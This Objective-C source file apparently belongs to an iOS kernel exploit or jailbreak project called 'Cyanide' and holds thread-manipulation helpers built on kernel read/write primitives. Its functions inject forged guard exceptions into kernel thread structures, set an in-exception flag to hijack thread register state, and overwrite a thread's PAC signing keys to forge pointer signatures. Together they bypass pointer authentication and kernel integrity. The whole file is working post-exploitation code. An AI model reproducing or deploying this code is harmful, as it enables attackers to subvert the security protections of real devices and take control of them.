//
//  Thread.m
//  Cyanide
//
//  Created by seo on 4/4/26.
//

#import "Thread.h"

#import <Foundation/Foundation.h>
#import "../kexploit/kutils.h"
#import "../kexploit/krw.h"
#import "../kexploit/kexploit_opa334.h"

// xnu-10002.81.5/osfmk/kern/ast.h
#define AST_GUARD               0x1000

// xnu-10002.81.5/osfmk/kern/thread.h
#define TH_IN_MACH_EXCEPTION    0x8000          /* Thread is currently handling a mach exception */

// xnu-11417.140.69/bsd/sys/reason.h
#define OS_REASON_GUARD         23

bool inject_guard_exception(uint64_t thread, uint64_t code)
{
    if (!is_kaddr_valid(thread) || !is_kaddr_valid(thread_get_t_tro(thread)))
    {
        printf("[%s:%d] got invalid thread/tro, not injecting exception since thread is dead\n", __FUNCTION__, __LINE__);
        return false;
    }

    // Snapshot, write, then verify every field. On any mismatch restore the
    // pre-write values so a freed/reused thread slot can never stay half-armed.
    if(SYSTEM_VERSION_GREATER_THAN_OR_EQUAL_TO(@"18.4")) {
        uint32_t oldReason = kread32(thread + off_thread_mach_exc_info_os_reason);
        uint32_t oldType   = kread32(thread + off_thread_mach_exc_info_exception_type);
        uint64_t oldCode   = kread64(thread + off_thread_mach_exc_info_code);
        uint32_t oldAst    = kread32(thread + off_thread_ast);

        kwrite32(thread + off_thread_mach_exc_info_os_reason, OS_REASON_GUARD);
        kwrite32(thread + off_thread_mach_exc_info_exception_type, 0);
        kwrite64(thread + off_thread_mach_exc_info_code, code);
        kwrite32(thread + off_thread_ast, oldAst | AST_GUARD);

        if (kread32(thread + off_thread_mach_exc_info_os_reason) != OS_REASON_GUARD ||
            kread32(thread + off_thread_mach_exc_info_exception_type) != 0 ||
            kread64(thread + off_thread_mach_exc_info_code) != code ||
            !(kread32(thread + off_thread_ast) & AST_GUARD)) {
            printf("[%s:%d] PARTIAL-WRITE ROLLBACK on thread %#llx — verify failed\n",
                   __FUNCTION__, __LINE__, thread);
            kwrite32(thread + off_thread_mach_exc_info_os_reason, oldReason);
            kwrite32(thread + off_thread_mach_exc_info_exception_type, oldType);
            kwrite64(thread + off_thread_mach_exc_info_code, oldCode);
            kwrite32(thread + off_thread_ast, oldAst);
            return false;
        }
    } else {
        uint64_t oldCode = kread64(thread + off_thread_guard_exc_info_code);
        uint32_t oldAst  = kread32(thread + off_thread_ast);

        kwrite64(thread + off_thread_guard_exc_info_code, code);
        kwrite32(thread + off_thread_ast, oldAst | AST_GUARD);

        if (kread64(thread + off_thread_guard_exc_info_code) != code ||
            !(kread32(thread + off_thread_ast) & AST_GUARD)) {
            printf("[%s:%d] PARTIAL-WRITE ROLLBACK on thread %#llx — verify failed\n",
                   __FUNCTION__, __LINE__, thread);
            kwrite64(thread + off_thread_guard_exc_info_code, oldCode);
            kwrite32(thread + off_thread_ast, oldAst);
            return false;
        }
    }
    return true;
}

void clear_guard_exception(uint64_t thread)
{
    if (!is_kaddr_valid(thread) || !is_kaddr_valid(thread_get_t_tro(thread))) {
        printf("[%s:%d] invalid thread/tro, skipping clear\n", __FUNCTION__, __LINE__);
        return;
    }

    uint32_t ast = kread32(thread + off_thread_ast);
    if (!(ast & AST_GUARD)) {
        // Not ours (already cleared, consumed, or slot reused): do not touch it.
        return;
    }
    kwrite32(thread + off_thread_ast, ast & ~(uint32_t)AST_GUARD);
    if (kread32(thread + off_thread_ast) & AST_GUARD) {
        printf("[%s:%d] UN-ARM VERIFY FAILED on thread %#llx\n", __FUNCTION__, __LINE__, thread);
    }

    if(SYSTEM_VERSION_GREATER_THAN_OR_EQUAL_TO(@"18.4")) {
        if(kread32(thread + off_thread_mach_exc_info_os_reason) == OS_REASON_GUARD && kread32(thread + off_thread_mach_exc_info_exception_type) == 0) {
            kwrite32(thread + off_thread_mach_exc_info_os_reason, 0);
            kwrite32(thread + off_thread_mach_exc_info_exception_type, 0);
            kwrite64(thread + off_thread_mach_exc_info_code, 0);
        }
    } else {
        kwrite64(thread + off_thread_guard_exc_info_code, 0);
    }
}

bool thread_get_state_wrapper(mach_port_t machThread, arm_thread_state64_internal *outState)
{
    mach_msg_type_number_t count = ARM_THREAD_STATE64_COUNT;
    kern_return_t kr = thread_get_state(machThread, ARM_THREAD_STATE64, (thread_state_t)outState, &count);
    if (kr != KERN_SUCCESS) {
        printf("[%s:%d] Unable to read thread state: 0x%x (%s)", __FUNCTION__, __LINE__, kr, mach_error_string(kr));
        return false;
    }
    return true;
}

bool thread_set_state_wrapper(mach_port_t machThread, uint64_t threadAddr, arm_thread_state64_internal *state)
{
    uint16_t options = 0;
    if (threadAddr) {
        options = thread_get_options(threadAddr);
        options |= TH_IN_MACH_EXCEPTION;
        thread_set_options(threadAddr, options);
    }

    kern_return_t kr = thread_set_state(machThread, ARM_THREAD_STATE64, (thread_state_t)state, ARM_THREAD_STATE64_COUNT);
    if (kr != KERN_SUCCESS) {
        printf("[%s:%d] Failed thread_set_state: 0x%x (%s)", __FUNCTION__, __LINE__, kr, mach_error_string(kr));
        return false;
    }

    if (threadAddr) {
        options &= ~TH_IN_MACH_EXCEPTION;
        thread_set_options(threadAddr, options);
    }
    return true;
}

bool thread_resume_wrapper(mach_port_t machThread)
{
    kern_return_t kr = thread_resume(machThread);
    if (kr != KERN_SUCCESS) {
        printf("[%s:%d] Unable to resume thread: 0x%x (%s)\n", __FUNCTION__, __LINE__, kr, mach_error_string(kr));
        return false;
    }
    return true;
}

// Read both words back after writing: a skipped write means the gadget would
// sign with the thread's PREVIOUS keys, producing a bad signature that would
// later be dispatched into the target. false = do not use this thread to sign.
bool thread_set_pac_keys(uint64_t threadAddr, uint64_t keyA, uint64_t keyB)
{
    if (!is_kaddr_valid(threadAddr))
        return false;
    kwrite64(threadAddr + off_thread_machine_rop_pid, keyA);
    kwrite64(threadAddr + off_thread_machine_jop_pid, keyB);
    uint64_t gotA = kread64(threadAddr + off_thread_machine_rop_pid);
    uint64_t gotB = kread64(threadAddr + off_thread_machine_jop_pid);
    if (gotA != keyA || gotB != keyB) {
        printf("[%s:%d] key read-back mismatch (thread 0x%llx): A %s (in=0x%llx out=0x%llx), B %s (in=0x%llx out=0x%llx)\n",
               __FUNCTION__, __LINE__, threadAddr,
               gotA == keyA ? "ok" : "MISMATCH", keyA, gotA,
               gotB == keyB ? "ok" : "MISMATCH", keyB, gotB);
        return false;
    }
    return true;
}
